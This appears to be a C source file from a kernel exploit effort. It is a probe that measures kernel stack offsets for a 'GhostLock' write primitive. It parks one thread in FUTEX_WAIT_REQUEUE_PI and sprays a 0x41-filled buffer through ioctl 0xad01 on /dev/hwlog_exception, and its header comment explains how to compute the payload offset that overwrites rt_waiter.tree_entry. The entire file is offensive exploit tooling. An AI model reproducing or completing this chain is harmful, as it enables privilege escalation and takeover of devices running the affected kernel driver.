/* geo_probe2 -- measure the two stack depths the GhostLock write primitive
 * needs, without relying on gdb breakpoints (QEMU's gdbstub does not honour
 * Z1 hardware breakpoints for this CPU model).
 *
 * Two threads park in the kernel, each leaving a fingerprint the host can read
 * straight out of memory:
 *
 *   "glwait"  blocks forever in FUTEX_WAIT_REQUEUE_PI, so its
 *             task_struct->pi_blocked_on (offset 0x998) still points at the
 *             live struct rt_mutex_waiter on its kernel stack.  Reading that
 *             pointer and subtracting task->stack (offset 0x20) gives the
 *             waiter depth directly.
 *
 *   "glcarr"  runs one ioctl(fd, 0xad01, buf) with buf filled with 0x41 and then
 *             spins in userspace without making another syscall, so the 1288
 *             bytes the kernel copied stay at their stack address.  A memory
 *             scan of that thread's stack finds the run.
 *
 * Both depths are offsets from the same syscall-entry SP, so the payload offset
 * that lands on rt_waiter.tree_entry is (waiter_off - carrier_off).
 *
 * Run with nokaslr; init_task is then at its link-time address.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#define ERECOVERY_WRITE_EVENT 0xad01

static uint32_t g_park, g_target;
static unsigned char g_carrier[0x508];

static void *blocker(void *arg)
{
	(void)arg;
	prctl(PR_SET_NAME, "glwait", 0, 0, 0);
	printf("[geo] glwait tid=%d blocking\n", (int)syscall(SYS_gettid));
	long r = syscall(SYS_futex, &g_park, FUTEX_WAIT_REQUEUE_PI, 0, NULL,
			 &g_target, 0);
	printf("[geo] glwait returned %ld errno=%d\n", r, errno);
	return NULL;
}

static void *carrier(void *arg)
{
	(void)arg;
	prctl(PR_SET_NAME, "glcarr", 0, 0, 0);
	int fd = (int)(intptr_t)arg;
	printf("[geo] glcarr tid=%d ioctl\n", (int)syscall(SYS_gettid));
	ioctl(fd, ERECOVERY_WRITE_EVENT, g_carrier);
	/* Nothing below may enter the kernel: that would push a new frame at the
	 * same depth and wipe the 1288 bytes we just copied. */
	for (;;)
		__asm__ __volatile__("yield" ::: "memory");
	return NULL;
}

int main(void)
{
	setvbuf(stdout, NULL, _IONBF, 0);
	printf("[geo] start pid=%d uid=%d\n", (int)getpid(), (int)getuid());

	int fd = open("/dev/hwlog_exception", O_RDWR);
	printf("[geo] hwlog fd=%d errno=%d\n", fd, errno);
	if (fd < 0)
		return 1;

	memset(g_carrier, 0x41, sizeof(g_carrier));

	pthread_t w, c;
	pthread_create(&w, NULL, blocker, NULL);
	usleep(150000);
	pthread_create(&c, NULL, carrier, (void *)(intptr_t)fd);
	usleep(150000);

	printf("[geo] ready\n");
	for (;;)
		sleep(5);
	return 0;
}
